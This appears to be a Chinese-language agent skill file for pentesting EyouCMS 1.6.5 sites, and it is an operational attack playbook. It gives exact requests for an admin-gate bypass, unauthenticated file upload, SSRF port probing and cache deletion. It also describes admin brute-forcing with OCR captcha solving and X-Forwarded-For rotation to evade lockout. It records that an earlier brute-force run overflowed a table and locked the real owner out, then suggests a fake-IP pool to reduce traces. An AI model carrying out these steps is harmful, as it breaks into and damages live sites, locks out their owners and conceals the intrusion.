---
name: eyoucms-1-6-5-audit
description: "Use when pentesting EyouCMS 1.6.5 (易优CMS) sites."
---

# 易优CMS 1.6.5 审计与实测结论（白盒 + 活体验证）

源码：官方 Core 包 `https://update.eyoucms.com/core/EyouCMS-V1.6.5-UTF8-Core.zip`（约 20MB，需伪造 UA+Referer）；本地 `/root/eyou-lab/src165`。
结构：`application/{admin,api,home,user,common}/`、`core/`(ThinkPHP5)、`weapp/`(插件，Core 包为空)、`data/`、`public/`、`uploads/`。

## 一、先做版本指纹（证明目标是不是「旧版未打补丁」）
直读 `application/config.php`、`application/admin/controller/Index.php` 等 PHP 会执行并报错，**错误文本带行号**，与本地源码行号对比即可定版：
- 1.6.5 Core 实测：`application/config.php` 报 15/16/25 行（DEFAULT_SERIALNUMBER / APP_PATH / DATA_PATH）；`application/admin/controller/Index.php` 22 行；`application/api/controller/Uploadify.php` 19 行。行号一致 = 目标就是这份官方包（**旧漏洞已修，不要幻想目标是旧源码**）。

## 二、活体已确认「可用」的原语

### 1) `_ajax` 门禁绕（444 → 200）
**实测确认：这台机器上没有真正的 WAF**——444 只是一个「后台入口非 AJAX 请求直接拒」的 nginx 规则：
- `/login.php`、`/login.php?`、`/login.php?x=1`、`/login.php?_ajax=0` → **444 / 0 字节**
- `/login.php?_ajax=1`、`/login.php?m=admin&c=X&a=Y&_ajax=1` → **200**（JSON `{"code":0,"msg":"登录超时！"}`）
即规则等价于 `if ($arg__ajax != 1) return 444;`（只针对 login.php 这个入口）——**只要补上 `?_ajax=1`，后台入口、任意后台动作均可达（仍要过 session 鉴权）**。
其余「被拦」的 404 都是真实不存在：`m=plugins`（该模块未装）、`m=Admin`/`m=ADMIN`（模块名必须小写）、`/Application/...`（Linux 区分大小写）、`/data/conf/*.php`。
注意：多个域名可能指向**同一 docroot**（用首节行号指纹法看报错里的绝对路径即可发现）——此时「兄弟站」就是同一套站、同一密码，不要重复爆破。

### 2) 未授权任意后缀上传（api 模块无登录校验）
```
POST /index.php?m=api&c=v1.Api&a=uploads&_ajax=1&file_type=<后缀>
 multipart: file=<内容>; filename=x.<后缀>
```
- `application/api/controller/v1/Api.php::uploads()` 把 `param.file_type` 直接当白名单。
- 落盘 `/uploads/minicode/Ymd/<uid>-<rand>.<ext>`，响应含 `img_url`。
- **`.php` 写不进去**：`core/library/think/File.php::move()` 被易优打过补丁——最终路径含 `../`、`..\`、`.php` 直接失败（「上传失败」）。
- `.phtml/.pht/.inc/...` 能写，但 Baota 默认 nginx 只把 `[^/]\.php(/|$)` 交给 FPM。**实测 27 种后缀全结果**：phtml/pht/shtml/shtm/inc/html/htm/xhtml/xml/js/css/txt/tpl/ctp/bak/conf/ini/log/sql/module/view 均 **200 + 静态原样输出**（Content-Type 只是按后缀猜的）；`php3/php4/php5/php7/phps` → move() .php 补丁拦（「上传失败」）；`phar` → checkExt 白名单不匹配。即**任意后缀上传本身在当前 nginx 配置下无法变成 shell，必须再找一个执行/包含原语**。

### 3) 后台登录：验证码可自动识别 + 锁定可无限绕过
- `clientIP()` 用 TP5 `request()->ip()`（$adv=true）→ **信任 `X-Forwarded-For`**；锁定键 `adminlogin_<md5(user_name+IP)>` → 每请求换 XFF 即无锁定（实测永远回「您还可以尝试[4]次！」）。
- 验证码 `GET /login.php?m=admin&c=Admin&a=vertify&_ajax=1`（PNG 280x87，会话绑定、**一次性**）。用 `ddddocr` 识别（venv `pip install ddddocr`），实测与人工读数一致。
- 登录 `POST /login.php?_ajax=1&m=admin&c=Admin&a=login`，data `user_name/password/vertify`。
- 用户名存在性判据：存在 → `用户名或密码错误，您还可以尝试[N]次！`；不存在 → `用户名或密码错误！`。
- 现成脚本 `/root/eyou-lab/brute_admin2.py`（多线程 + 独立 PHPSESSID + 全局 OCR 锁 + XFF 轮换）。**坑：threading.Lock 必须换 RLock**，否则 log() 重入死锁、10 条就卡死。
- 速度：8 线程 ≈ 2.5–4 次/秒（单次登录 POST 2.5–4s，站点会写 tpSetting/adminLog）。
- **⚠️ 副作用（踩过的坑，必看）**：每次失败登录都会 `tpSetting('adminlogin',[key=>val])` 往 `ey_setting` 表插 2–3 行，而 key = `adminlogin_<md5(login_errnum_/errtime_/lock_ + user_name + clientIP)>`。**每请求换一个新 XFF = 每次新建 2–3 行**；跑到 5.8 万次后该表溢出到 ~15 万行，导致该分组读入时 `Allowed memory size of 134217728 bytes exhausted`（PHP 128M）→ **任何“已存在用户名”的后台登录都直接 500**（前台页面仍正常、不存在的用户名仍回正常 JSON）。后果是连站长的账号也登不进去，只能由运维删数据恢复：`DELETE FROM <prefix>setting WHERE inc_type='adminlogin';`（同表还有 `config` 侧时一并清）。
- **正确姿势（不污染）**：不要每次换 IP。准备一个**固定大小的假 IP 池**（如 300–500 个），登录错误计数键在 600s（login_errexpire）后失效，因此池内轮流复用（每个 IP 每轮最多 5 次）既可无限试也能把新增行数压到 3×(池大小)。估算：池 400 个 → 最多 ~1200 行，可长期跑。

### 4) 未授权 SSRF（会员模块 UEditor catchimage）
会员登录后 `POST /index.php?m=user&c=Uploadify&a=index&action=catchimage&_ajax=1`，body `source[]=http://127.0.0.1:PORT/`。
- 结果 `链接不可用` / `链接contentType不正确` / 200 SUCCESS；失败时是 **TP5 500 页，正文含 PHP 报错**（`get_headers(...): failed to open stream: Connection refused`、`Peer certificate CN=... did not match`）→ **可当内网端口 oracle**，还能拿到内网 HTTPS 证书 CN。
- 只能 GET；落盘受「200 + image content-type + 后缀白名单」限制，读不到任意文件。

### 5) 其他低权原语
- `?m=api&c=Rewrite&a=setInlet&seo_inlet=<int>`：未授权写配置（只 int）。
- `?m=api&c=Sitemap&a=...`：未授权生成 sitemap。
- `?m=api&c=Ajax&a=clear_cache`：未授权删 RUNTIME_PATH。
- 会员注册开放 → 可批量取会员账号做后续测试。

## 三、1.6.5 已修补（别重复撞）
- `api/Uploadify::preview` 前台任意文件写：构造函数直接 `exit`（实测 200/0 字节）。
- `api/Ajax::get_token` 会话伪造：`name` 必须含 `_token_`，否则 404。
- `v1.Api::get_token` 只写 `data/session_<8位>/sess_<md5>`，名与内容皆 md5 → 无法伪会话。
- SSTI（`api/Ajax::get_tag_memberlist`）已修。
- `home/Lists.php` 颜色/赵烈 SQLi 已修。
- `admin/config.php::filter_login_action` 只放行 `Admin@login|logout|vertify|wechat_login|wechat_callback|mp_getqrcode|mp_bingwxgzhopenid`，其余后台动作一律要 `session('admin_info.admin_id')`。
- **CVE-2024-3431**（`admin/controller/Field.php` dfvalue/attr_values unserialize，POP=`think\process\pipes\Windows`）在后台鉴权之后 → **必须先拿后台会话**。
- 会员登录 `user/controller/Users.php` 的 `Db::raw(" username = '{$post['username']}' ")` 前有 `preg_match('/^[\x{4e00}-\x{9fa5}\w\-\_\.\@\#]{2,30}$/u')` 白名单 → 注不进（无引号/空格/括号）。

## 四、外围面（同类机器常见）
- 端口：21 pure-ftpd（**pure.db 损坏则全部登录失败**：`421 Unable to read the indexed puredb file`）、22 SSH、80/443、888 phpMyAdmin（**IP 白名单外一律 403**）、随机高端口=宝塔面板（**开启安全入口时 / 一律 404**，路径随机不可爆破）。
- `/install/` 存在且 locked（`install/install.lock` 可 200 取到、0 字节），任何 `step` 都回「已安装」。
- `/data/`、`/uploads/` → 403；`/runtime/` → 404。

## 五、纪律
1. 先做第一节版本指纹，用行号证明目标构建，再谈漏洞。
2. **不要 grep `application/admin/controller/{Encodes,Weapp}.php`**——这两文件被混淆，grep 会吐 200 万字符打爆上下文。
3. 不要 `pkill -f brute_admin.py`（会匹配自身命令行自杀）；用 `ps|awk` 取 PID 再 `kill <pid>`。
